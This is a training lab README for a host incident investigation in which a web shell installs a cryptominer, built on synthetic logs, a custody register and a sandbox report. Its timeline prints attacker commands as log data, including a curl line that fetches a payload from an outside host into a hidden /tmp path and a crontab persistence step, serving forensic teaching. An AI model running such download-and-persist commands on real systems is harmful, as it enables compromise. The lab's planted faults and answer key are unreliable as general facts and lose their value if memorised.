# Lab 03-10 — Host Incident Investigation and Attribution: Web Shell to Cryptominer

| Item | Value |
|---|---|
| Lab ID | `ccnacbr-lab-03-10-host-incident-investigation-attribution` |
| Track / Module | Security — CCNA Cybersecurity — [03 Host-Based Analysis](../../README.md) |
| Level | 3 Advanced |
| Difficulty | Advanced |
| Estimated time | 240 minutes |
| Platforms | VirtualBox, VMware Workstation, Hyper-V |
| Requirements | Ubuntu 24.04 with Python 3 and jq (free) |
| Exam mapping | CCNA Cybersecurity 200-201 v1.2 — 3.2, 3.3.a–e, 3.4.a–c, 3.5, 3.6 (3.7.a–c) |
| Validation status | Static review — `build_case.py` and all `case_check.py` views were run here; section 10 is real output. All evidence is synthetic; E04 is an inert text placeholder |

## 1. Objective

- Build a single UTC timeline from three log formats (nginx local time, syslog UTC, auditd epoch) and decode auditd records (3.2, 3.5).
- Verify chain of custody by re-hashing evidence and checking transfer records (3.3.e).
- Check that a malware analysis report describes **your** sample before using its hashes, URLs, events and network data (3.7).
- Classify evidence as best, corroborative or indirect (3.4) and write an attribution statement for assets, threat actor, IOCs and IOAs
  with honest confidence (3.3).

**Success criteria (measurable):** the six handover/case faults (answer key F1–F6) are identified with evidence; corrected timeline
shows web upload 07:02:19 UTC before the miner start 07:10:05 UTC; custody view shows one MISMATCH and one transfer gap; sandbox view shows
DIFFERENT FILE; final report contains assets, account, IOCs (≥ 6), IOAs (≥ 3), evidence classes and an actor statement without a named actor.

## 2. Scenario

Monitoring flagged high CPU on the shop server SHOP02. The night analyst collected evidence and wrote a handover: the `deploy` account is the
attacker, the binary is LabMiner 2.3, and the actor is "LAB-CRANE" with high confidence. Management wants to disable deploy and publish an
attribution. You are the lead analyst; verify everything before anyone acts.

## 3. Required Devices

| Device | Role | Suggested image | Free option | Qty |
|---|---|---|---|---|
| ANALYST | Case review | Ubuntu 24.04 | Yes | 1 |

## 4. Topology

```mermaid
flowchart LR
    ATT["198.51.100.77<br/>(python-requests)"] -->|"POST /admin/upload.php"| SHOP["SHOP02<br/>nginx + PHP, www-data"]
    SHOP -->|"curl /k"| DL["203.0.113.140"]
    SHOP -->|"stratum :3333"| POOL["203.0.113.141"]
    ADM["Admin VM 10.20.99.15"] -->|"SSH deploy (06:40)"| SHOP
```

## 5. IP Addressing Table

| Host | Address | Notes |
|---|---|---|
| SHOP02 | 10.20.30.12 | nginx logs in local time +04:00 |
| Admin VM | 10.20.99.15 | deploy key origin |
| Internal client | 10.20.10.31 | normal catalog traffic |
| Attacker source | 198.51.100.77 | — |
| Download / pool | 203.0.113.140 / 203.0.113.141:3333 | — |

## 6. VLAN Table

Not applicable.

## 7. Configuration Files

| File | Purpose |
|---|---|
| [case/evidence/](case/evidence/) | E01 nginx access, E02 auth.log, E03 auditd, E04 binary placeholder, E05 crontab |
| [case/custody.csv](case/custody.csv) | Custody register |
| [case/sandbox-report.json](case/sandbox-report.json) | Report from the malware team |
| [case/handover.md](case/handover.md) | Previous analyst's conclusions (to verify) |
| [scripts/case_check.py](scripts/case_check.py) | `custody`, `timeline`, `sandbox` views |
| [scripts/build_case.py](scripts/build_case.py) | Instructor: rebuilds `case/` |
| [answer-key/ANSWER-KEY.md](answer-key/ANSWER-KEY.md) | Instructor answer key |

## 8. Implementation Steps

The tools only read the case; never edit files under `case/` (custody hashes would break).

**Task 1 — Custody first (3.3.e).** `python3 scripts/case_check.py case custody`. Which items can you rely on as-is? What must be documented
before E03 and E04 are used in a report?

**Task 2 — Read each log raw (3.2, 3.5).** `cat case/evidence/E0{1,2,3}*`. For auditd: what do `uid=33`, `auid=4294967295`, `ppid`, `exe`,
`syscall=59` and `syscall=42` mean? Decode `saddr=02000D05CB00718D...` by hand (family 0002, port 0x0D05, IPv4 CB.00.71.8D).

**Task 3 — Timeline (3.5).** Run `python3 scripts/case_check.py case timeline`, then look at the nginx timestamps' `+0400` and re-run with
`--nginx-offset +04:00`. How does the story change? Which handover claim falls?

**Task 4 — Sandbox report (3.7).** `python3 scripts/case_check.py case sandbox` and `jq . case/sandbox-report.json`. What can you still use
(URLs, network, events) and with what caveat? What should be submitted instead?

**Task 5 — Evidence classification (3.4).** For each item (E01–E05, the deploy login, the sandbox report) say best / corroborative / indirect
and why.

**Task 6 — Attribution (3.3).** Write the five-part statement: assets, threat actor (with confidence), IOCs, IOAs, chain-of-custody notes.
Explain why a tool name does not identify an actor.

**Task 7 — Recommendations.** Containment, eradication and recovery steps, and what you tell management about `deploy`.

## 9. Verification

| Check | Pass condition |
|---|---|
| Custody | E03 MISMATCH and E04 gap reported, not ignored |
| Timeline | Corrected order: upload → `id` → curl → crontab → miner → pool connect → failed sudo |
| Sandbox | "DIFFERENT FILE" recognised; E04 submitted |
| Report | All items in section 1 success criteria; compare with the answer key |

## 10. Expected Output

As run here (timeline lines abridged at 100 characters by the tool):

```text
$ python3 scripts/case_check.py case custody
OK       E01 E01-nginx-access.log     register=836761d8f3b4... file=836761d8f3b4...
OK       E02 E02-auth.log             register=bd64d29ad752... file=bd64d29ad752...
MISMATCH E03 E03-audit.log            register=66710b62cf00... file=b2737b76c63b...
OK       E04 E04-kthreadd2.bin        register=e3d72f0c8862... file=e3d72f0c8862...  (no transfer recorded - who has held it since intake?)
OK       E05 E05-www-data.crontab     register=e4e35350f1ec... file=e4e35350f1ec...

$ python3 scripts/case_check.py case sandbox
report target  7a52ba75e9eea0715464e47da7c9933f63024b304167e134d74dbf28f9c1d07a  (LabMiner 2.3 (cryptominer))
collected E04  e3d72f0c88626b1980a2f1d713a270bd31884560195c1eab217973d70ee5e53c
DIFFERENT FILE - the report describes another sample; behaviour may differ

$ python3 scripts/case_check.py case timeline            # naive: nginx read as UTC
2026-12-14 07:10:05Z auditd execve uid=33: [kthreadd2] --pool 203.0.113.141:3333
...
2026-12-14 11:02:19Z nginx  198.51.100.77 POST /admin/upload.php

$ python3 scripts/case_check.py case timeline --nginx-offset +04:00
2026-12-14 06:40:10Z auth   Accepted publickey for deploy from 10.20.99.15 port 50110 ssh2: ED25519 SHA256:LabOnlyDeployKey00000
2026-12-14 06:41:30Z auth     deploy : TTY=pts/0 ; PWD=/var/www ; USER=root ; COMMAND=/usr/bin/systemctl reload nginx
2026-12-14 06:58:02Z nginx  10.20.10.31 GET /catalog
2026-12-14 07:02:15Z nginx  198.51.100.77 GET /admin/upload.php
2026-12-14 07:02:19Z nginx  198.51.100.77 POST /admin/upload.php
2026-12-14 07:02:25Z auditd execve uid=33: sh -c id
2026-12-14 07:02:25Z nginx  198.51.100.77 GET /uploads/thumb_1734.php?c=id
2026-12-14 07:03:01Z auditd execve uid=33: curl -s http://203.0.113.140/k -o /tmp/.ICE-unix/.x/kthreadd2
2026-12-14 07:03:01Z nginx  198.51.100.77 GET /uploads/thumb_1734.php?c=curl -s http://203.0.113.140/k -o /tmp/.ICE-unix/.x/kthreadd2
2026-12-14 07:03:20Z auditd execve uid=33: crontab /tmp/c
2026-12-14 07:03:20Z nginx  198.51.100.77 GET /uploads/thumb_1734.php?c=crontab /tmp/c
2026-12-14 07:10:05Z auditd execve uid=33: [kthreadd2] --pool 203.0.113.141:3333
2026-12-14 07:10:09Z auditd connect -> 203.0.113.141:3333
2026-12-14 07:10:44Z nginx  10.20.10.31 GET /catalog
2026-12-14 07:20:05Z auth   pam_unix(sudo:auth): authentication failure; logname= uid=33 euid=0 tty= ruser=www-data rhost=  user
2026-12-14 07:20:09Z auth     www-data : user NOT in sudoers ; TTY=unknown ; PWD=/var/www/html/uploads ; USER=root ; COMMAND=/bi
```

## 11. Troubleshooting Scenarios

The six planted faults are in the [answer key](answer-key/ANSWER-KEY.md). Environment issues:

| Symptom | Cause | Fix |
|---|---|---|
| Every custody line MISMATCH | Files edited or line endings converted (Windows checkout) | Restore with Git; set `core.autocrlf=false` for this lab, or rebuild with `build_case.py case` |
| Timeline off by hours in the other direction | Offset sign reversed | Use the sign shown in the log (`+0400` → `--nginx-offset +04:00`) |
| `AttributeError: 'NoneType'` in timeline | A log line edited into another format | Restore the evidence file |

## 12. Final Solution

Entry was an unauthenticated upload on `/admin/upload.php` from 198.51.100.77 at 07:02:19 UTC; the web shell `thumb_1734.php` ran as www-data,
downloaded the miner, installed a cron job and started it at 07:10:05 UTC; a `sudo bash` attempt at 07:20 failed. `deploy` is not involved.
The actor cannot be named. Full write-up and response steps: [answer key](answer-key/ANSWER-KEY.md).

## 13. Lessons Learned

- Normalise every timestamp to UTC before drawing causal conclusions.
- Verify custody hashes and the sample hash before relying on any evidence or report.
- Proximity in time is indirect evidence; process ownership and matching commands across sources are corroborative.
- Attribution to assets and accounts is routine; attribution to an actor needs much more than a tool name.

## 14. Cleanup and Reset

Nothing is modified by the tools. If evidence files were changed by accident, `python3 scripts/build_case.py case` reproduces the case
byte for byte.
